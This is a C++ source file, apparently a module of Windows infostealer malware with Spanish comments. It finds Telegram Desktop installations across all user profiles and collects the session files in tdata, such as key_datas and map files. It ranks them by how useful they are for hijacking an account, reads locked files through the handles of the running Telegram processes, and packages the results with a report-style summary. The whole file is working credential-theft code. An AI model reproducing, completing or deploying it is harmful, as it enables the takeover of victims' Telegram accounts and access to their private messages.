#include "tgsteal.h"
#include "fhandle.h"
#include "../utils/str.h"
#include <windows.h>
#include <tlhelp32.h>
#include <filesystem>
#include <fstream>
#include <map>
#include <algorithm>
#include <cctype>

namespace fs = std::filesystem;

namespace {

std::string EnvW(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}

std::string LowerS(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}

// Pids extra por nombre de exe (por si TokenPids no lo caza)
void PidsByExe(const wchar_t* exe, std::vector<DWORD>& out) {
    std::wstring want = exe;
    for (auto& c : want) c = (wchar_t)towlower(c);
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(s, &pe)) {
        do {
            std::wstring n = pe.szExeFile;
            for (auto& c : n) c = (wchar_t)towlower(c);
            if (n == want) out.push_back(pe.th32ProcessID);
        } while (Process32NextW(s, &pe));
    }
    CloseHandle(s);
}

bool IsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}

void FindBases(std::vector<std::string>& bases) {
    std::vector<std::string> roams;
    std::string cr = EnvW(L"APPDATA");
    if (!cr.empty()) roams.push_back(cr);
    std::error_code ec;
    fs::directory_iterator it("C:\\Users", ec);
    if (!ec) {
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_directory(ec2) || ec2) continue;
            std::string n = LowerS(e.path().filename().string());
            if (n == "public" || n == "default" || n == "default user" ||
                n == "all users" || n.empty())
                continue;
            std::string r = e.path().string() + "\\AppData\\Roaming";
            std::error_code ec3;
            if (IsDir(r)) roams.push_back(r);
        }
    }
    std::sort(roams.begin(), roams.end());
    roams.erase(std::unique(roams.begin(), roams.end()), roams.end());
    for (auto& r : roams) {
        std::string b = r + "\\Telegram Desktop";
        if (IsDir(b)) bases.push_back(b);
    }
    std::sort(bases.begin(), bases.end());
    bases.erase(std::unique(bases.begin(), bases.end()), bases.end());
}

bool Blocked(const std::string& relLow) {
    const char* blk[] = {"user_data", "tdummy", "dumps", "emoji",
                         "sticker", "test_dc", "working", ".tmp", ".temp",
                         "/logs", "\\logs", "thumbnails", "video_calls"};
    for (auto b : blk) {
        if (relLow.find(b) != std::string::npos) return true;
    }
    // caches: bloquear todo lo que sea cache salvo que sea map/settings clave
    if (relLow.find("cache") != std::string::npos) return true;
    return false;
}

int Prio(const std::string& relLow, const std::string& fnameLow) {
    if (fnameLow == "key_datas") return 0;
    if (relLow.find("d877f783d5d3ef8c") != std::string::npos) return 1;
    if (fnameLow.rfind("map", 0) == 0) return 2;
    if (fnameLow == "s0" || fnameLow == "s1" || fnameLow.rfind("s", 0) == 0) return 2;
    if (fnameLow.find("setting") != std::string::npos) return 2;
    if (fnameLow.find("shortcut") != std::string::npos) return 3;
    return 2;
}

std::string TrimS(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && ((unsigned char)s[a] <= 0x20)) a++;
    while (b > a && ((unsigned char)s[b - 1] <= 0x20)) b--;
    return s.substr(a, b - a);
}

bool AllSameDigit(const std::string& d) {
    if (d.empty()) return true;
    for (size_t i = 1; i < d.size(); i++)
        if (d[i] != d[0]) return false;
    return true;
}

bool ValidPhone(const std::string& digits) {
    if (digits.size() < 8 || digits.size() > 15) return false;
    if (digits[0] == '0') return false;
    if (AllSameDigit(digits)) return false;
    return true;
}

bool IsUserCh(char c) {
    return (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
           (c >= '0' && c <= '9') || c == '_';
}

bool HasLetter(const std::string& s) {
    for (unsigned char c : s) {
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
            c >= 0xC0)  // letra acentuada UTF-8
            return true;
    }
    return false;
}

std::string LowerAsc(const std::string& s) {
    std::string o = s;
    for (auto& c : o) {
        if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
    }
    return o;
}

bool GarbageName(const std::string& s) {
    std::string l = LowerAsc(s);
    const char* bad[] = {"telegram", "desktop", "setting", "config", "map",
                         "data", "cache", "session", "passcode", "dc ble", "test"};
    for (auto b : bad) {
        if (l.find(b) != std::string::npos) return true;
    }
    if (s.size() < 2 || s.size() > 64) return true;
    if (!HasLetter(s)) return true;
    return false;
}

// Extrae siguiente string legible tras un marcador (first_name, etc.)
std::string NextName(const std::string& blob, size_t from) {
    size_t n = blob.size();
    size_t i = from;
    // saltar hasta 160 bytes de basura (longitudes, \0, ":, etc.)
    size_t lim = (std::min)(n, from + 160);
    while (i < lim) {
        unsigned char c = (unsigned char)blob[i];
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || c >= 0xC0;
        if (ok) break;
        i++;
    }
    if (i >= lim) return {};
    size_t s = i;
    while (i < n && (i - s) < 64) {
        unsigned char c = (unsigned char)blob[i];
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
                  (c >= '0' && c <= '9') || c == ' ' || c == '.' || c == '-' ||
                  c == '_' || c >= 0x80;
        if (!ok) break;
        i++;
    }
    std::string o = TrimS(blob.substr(s, i - s));
    // cortar colas típicas ("username...", datos pegados)
    if (o.size() > 64) o.resize(64);
    o = TrimS(o);
    if (o.size() < 2 || o.size() > 32) return {};
    if (GarbageName(o)) return {};
    // debe parecer nombre: al menos 2 letras
    int letters = 0;
    for (unsigned char c : o) {
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || c >= 0xC0)
            letters++;
    }
    if (letters < 2) return {};
    return o;
}

}  // namespace

TgOut StealTelegram() {
    TgOut o;
    std::vector<std::string> bases;
    FindBases(bases);
    if (bases.empty()) {
        o.summary = "\xF0\x9F\x93\xB1" "Telegram" "\xF0\x9F\x93\xB1" "\n"
                    "  \xE2\x80\xA2" " No Telegram Desktop found";
        return o;
    }
    std::string base = bases[0];
    std::string tdata = base + "\\tdata";
    if (!IsDir(tdata)) {
        o.summary = "\xF0\x9F\x93\xB1" "Telegram" "\xF0\x9F\x93\xB1" "\n"
                    "  \xE2\x80\xA2" " No tdata found";
        return o;
    }
    o.found = true;
    o.tdataPath = tdata;

    std::vector<DWORD> pids;
    TokenPids("Telegram Desktop", pids);
    {
        std::vector<DWORD> extra;
        PidsByExe(L"Telegram.exe", extra);
        for (auto p : extra) {
            if (std::find(pids.begin(), pids.end(), p) == pids.end())
                pids.push_back(p);
        }
    }

    struct Cand {
        std::string full;
        std::string rel;
        uint64_t sz = 0;
        int prio = 3;
    };
    std::vector<Cand> cands;
    {
        std::error_code ec;
        fs::recursive_directory_iterator it(tdata, ec);
        if (!ec) {
            for (auto& e : it) {
                std::error_code ec2;
                if (!e.is_regular_file(ec2) || ec2) continue;
                std::string full = e.path().string();
                std::string rel = full.size() > base.size() + 1
                                      ? full.substr(base.size() + 1)
                                      : e.path().filename().string();
                std::string relLow = LowerS(rel);
                // normalizar separador
                for (auto& c : relLow) {
                    if (c == '/') c = '\\';
                }
                if (Blocked(relLow)) continue;
                std::error_code ec3;
                auto sz = fs::file_size(e.path(), ec3);
                if (ec3 || sz == 0 || sz > 8 * 1024 * 1024) continue;
                std::string fn = LowerS(e.path().filename().string());
                cands.push_back({full, rel, (uint64_t)sz, Prio(relLow, fn)});
                if (cands.size() > 400) break;
            }
        }
    }
    // key_datas en raiz de tdata por si el walk lo salto
    {
        std::string kd = tdata + "\\key_datas";
        bool have = false;
        for (auto& c : cands) {
            if (LowerS(c.full) == LowerS(kd)) {
                have = true;
                break;
            }
        }
        if (!have) {
            std::error_code ec;
            if (fs::is_regular_file(kd, ec)) {
                auto sz = fs::file_size(kd, ec);
                if (!ec && sz > 0 && sz <= 8 * 1024 * 1024)
                    cands.push_back({kd, "tdata\\key_datas", (uint64_t)sz, 0});
            }
        }
    }

    std::sort(cands.begin(), cands.end(), [](const Cand& a, const Cand& b) {
        if (a.prio != b.prio) return a.prio < b.prio;
        return a.sz < b.sz;
    });

    const size_t kMaxFiles = 64;
    const uint64_t kMaxTotal = 20 * 1024 * 1024;
    uint64_t total = 0;

    for (auto& c : cands) {
        if (o.files.size() >= kMaxFiles) break;
        if (total + c.sz > kMaxTotal) continue;
        std::vector<uint8_t> buf;
        bool ok = false;
        {
            std::ifstream f(c.full, std::ios::binary);
            if (f) {
                buf.assign((std::istreambuf_iterator<char>(f)),
                           std::istreambuf_iterator<char>());
                ok = !buf.empty();
            }
        }
        if (!ok && !pids.empty()) {
            std::vector<uint8_t> lb;
            if (ReadLockedFile(pids, c.full, lb) && !lb.empty()) {
                buf = std::move(lb);
                ok = true;
            }
        }
        if (!ok || buf.empty()) continue;

        TgFile tf;
        tf.rel = c.rel;
        for (auto& ch : tf.rel) {
            if (ch == '/') ch = '\\';
        }
        tf.data = buf;
        total += buf.size();
        o.files.push_back(std::move(tf));
    }

    o.nfiles = (int)o.files.size();

    std::string r = "\xF0\x9F\x93\xB1" "Telegram" "\xF0\x9F\x93\xB1" "\n";
    if (!o.found || o.files.empty()) {
        r += "  \xE2\x80\xA2" " No session found";
    } else {
        r += "  \xE2\x80\xA2" " Path: " + o.tdataPath + "\n";
        r += "  \xE2\x80\xA2" " Files: " + std::to_string(o.nfiles);
    }
    o.summary = r;
    return o;
}
